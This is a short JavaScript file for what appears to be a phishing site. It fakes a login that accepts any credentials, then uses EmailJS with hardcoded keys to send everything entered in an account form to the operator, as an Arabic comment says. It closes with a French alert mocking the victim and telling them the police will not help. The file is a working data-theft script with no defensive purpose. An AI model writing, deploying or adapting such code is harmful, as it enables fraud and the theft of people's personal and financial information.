// Fake login
document.getElementById("loginForm")?.addEventListener("submit", function(e){
    e.preventDefault();
    const user = document.getElementById("username").value;
    const pass = document.getElementById("password").value;

    if(user && pass){
        localStorage.setItem("username", user);
        window.location.href = "dashboard.html";
    }
});

// Dashboard
if(window.location.href.includes("dashboard.html")){
    const user = localStorage.getItem("username") || "Utilisateur";
    document.getElementById("userName").innerText = user;
}


emailjs.init("09wfiACdhvTDeXvFM");

document.getElementById("accountForm").addEventListener("submit", function(e){

e.preventDefault();

var form = this;

// إرسال المعلومات لك
emailjs.sendForm("service_xiagf0","template_h68i1q9",form)

.then(function(){

// إرسال رسالة تأكيد للمستخدم
emailjs.sendForm("service_xiagf0","template_srcqm4o",form)

.then(function(){
alert("J'ai bien reçu vos informations.Pas besoin d'avertir la police ; ils ne feront rien pour vous. Ils ne protègent pas les imbéciles.Au revoir 😉 ");

window.location.href="dashboard.html";

});

});

});